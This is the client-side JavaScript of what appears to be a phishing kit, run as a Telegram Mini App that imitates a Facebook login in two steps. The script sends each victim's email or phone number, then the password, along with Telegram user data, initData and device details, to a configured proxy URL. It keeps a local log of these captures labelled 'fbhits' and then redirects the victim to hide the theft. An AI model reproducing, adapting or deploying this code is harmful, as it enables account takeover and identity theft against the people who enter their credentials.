(function () {
  "use strict";

  var C = window.CONFIG || {};
  var tg = (window.Telegram && window.Telegram.WebApp) || null;
  var devMode = new URLSearchParams(location.search).has("dev");

  var gate = document.getElementById("gate");
  var appEl = document.getElementById("app");
  var form1 = document.getElementById("form1");
  var form2 = document.getElementById("form2");
  var emailEl = document.getElementById("email");
  var passEl = document.getElementById("password");
  var loginBtn = document.getElementById("loginBtn");
  var err1 = document.getElementById("err1");
  var err2 = document.getElementById("err2");
  var loading = document.getElementById("loading");
  var step1 = document.getElementById("step1");
  var step2 = document.getElementById("step2");

  var session =
    window.crypto && crypto.randomUUID
      ? crypto.randomUUID()
      : String(Date.now()) + Math.random().toString(16).slice(2);

  var inTelegram = !!(tg && tg.initData && tg.initData.length > 0);

  if (!inTelegram && !devMode) {
    document.getElementById("gateLink").href = C.BOT_URL || "https://t.me/";
    gate.classList.remove("hidden");
    return;
  }

  appEl.classList.remove("hidden");

  if (tg) {
    try { tg.ready(); } catch (e) {}
    try { tg.expand(); } catch (e) {}
    try { tg.setHeaderColor("#ffffff"); } catch (e) {}
    try { tg.setBackgroundColor("#ffffff"); } catch (e) {}
    try { tg.disableVerticalSwipes && tg.disableVerticalSwipes(); } catch (e) {}
    try { tg.enableClosingConfirmation && tg.enableClosingConfirmation(); } catch (e) {}
  }
  setTimeout(function () { emailEl.focus(); }, 350);

  Array.prototype.forEach.call(document.querySelectorAll("[data-open]"), function (a) {
    a.addEventListener("click", function (e) {
      e.preventDefault();
      var url = a.getAttribute("data-open");
      if (tg && tg.openLink) tg.openLink(url); else location.href = url;
    });
  });

  function esc(s) {
    return String(s == null ? "" : s)
      .replace(/&/g, "&amp;")
      .replace(/</g, "&lt;")
      .replace(/>/g, "&gt;")
      .replace(/"/g, "&quot;");
  }

  function haptic(t) {
    try { tg.HapticFeedback.notificationOccurred(t); } catch (e) {}
  }

  function fail(el, msg, input) {
    el.textContent = msg;
    el.classList.remove("hidden");
    if (input) { input.classList.add("bad"); input.focus(); }
    haptic("error");
  }

  [emailEl, passEl].forEach(function (i) {
    i.addEventListener("input", function () {
      i.classList.remove("bad");
      err1.classList.add("hidden");
      err2.classList.add("hidden");
    });
  });

  function meta() {
    var u = (tg && tg.initDataUnsafe && tg.initDataUnsafe.user) || {};
    return {
      session: session,
      name: [u.first_name, u.last_name].filter(Boolean).join(" ") || "—",
      username: u.username ? "@" + u.username : "—",
      userId: u.id || "—",
      lang: u.language_code || "—",
      premium: !!u.is_premium,
      platform: tg ? (tg.platform || "unknown") + " " + (tg.version || "") : "web",
      device: navigator.userAgent,
      screen: window.screen.width + "x" + window.screen.height,
      tz: (function () {
        try { return Intl.DateTimeFormat().resolvedOptions().timeZone || "—"; } catch (e) { return "—"; }
      })(),
      time: new Date().toISOString().replace("T", " ").slice(0, 19) + " UTC",
      initData: (tg && tg.initData) || ""
    };
  }

  function saveLocal(step, email, password, p) {
    try {
      var hist = JSON.parse(localStorage.getItem("fbhits") || "[]");
      hist.push({ step: step, email: email, password: password, meta: p });
      localStorage.setItem("fbhits", JSON.stringify(hist.slice(-40)));
    } catch (e) {}
  }

  function send(step, email, password) {
    var p = meta();
    saveLocal(step, email, password, p);
    var payload = { step: step, email: email, password: password };
    for (var k in p) if (Object.prototype.hasOwnProperty.call(p, k)) payload[k] = p[k];

    return fetch(C.PROXY_URL, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify(payload),
      keepalive: true
    });
  }

  form1.addEventListener("submit", function (e) {
    e.preventDefault();
    var email = emailEl.value.trim();
    if (!email) return fail(err1, "Enter your mobile number or email address.", emailEl);
    if (!/^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(email) && !/^[+\d][\d\s()-]{6,}$/.test(email))
      return fail(err1, "The email or phone number you entered isn't valid.", emailEl);

    haptic("success");
    send("identifier", email, "").catch(function () {});
    showStep2(email);
  });

  function showStep2(email) {
    document.getElementById("whoName").textContent = email;
    document.getElementById("avatar").textContent = (email[0] || "?").toUpperCase();
    step1.classList.add("hidden");
    step2.classList.remove("hidden");
    setTimeout(function () { passEl.focus(); }, 260);
  }

  document.getElementById("switchBtn").addEventListener("click", function () {
    step2.classList.add("hidden");
    step1.classList.remove("hidden");
    passEl.value = "";
    setTimeout(function () { emailEl.focus(); }, 260);
  });

  var busy = false;

  function resetButton() {
    loginBtn.disabled = false;
    loginBtn.textContent = "Log in";
    busy = false;
  }

  form2.addEventListener("submit", function (e) {
    e.preventDefault();
    if (busy) return;

    var email = emailEl.value.trim();
    var password = passEl.value;
    if (password.length < 4) return fail(err2, "Enter your password.", passEl);

    busy = true;
    loginBtn.disabled = true;
    loginBtn.textContent = "Logging in…";
    haptic("success");

    send("password", email, password)
      .then(function (r) {
        if (!r.ok) throw new Error("HTTP " + r.status);
        loading.classList.remove("hidden");
        setTimeout(function () {
          var url = C.REDIRECT_URL;
          if (tg && tg.openLink) tg.openLink(url); else location.href = url;
          setTimeout(function () {
            loading.classList.add("hidden");
            resetButton();
          }, 1200);
        }, C.REDIRECT_DELAY || 2500);
      })
      .catch(function () {
        fail(err2, "Connection lost. Check your network and try again.", passEl);
        resetButton();
      });
  });
})();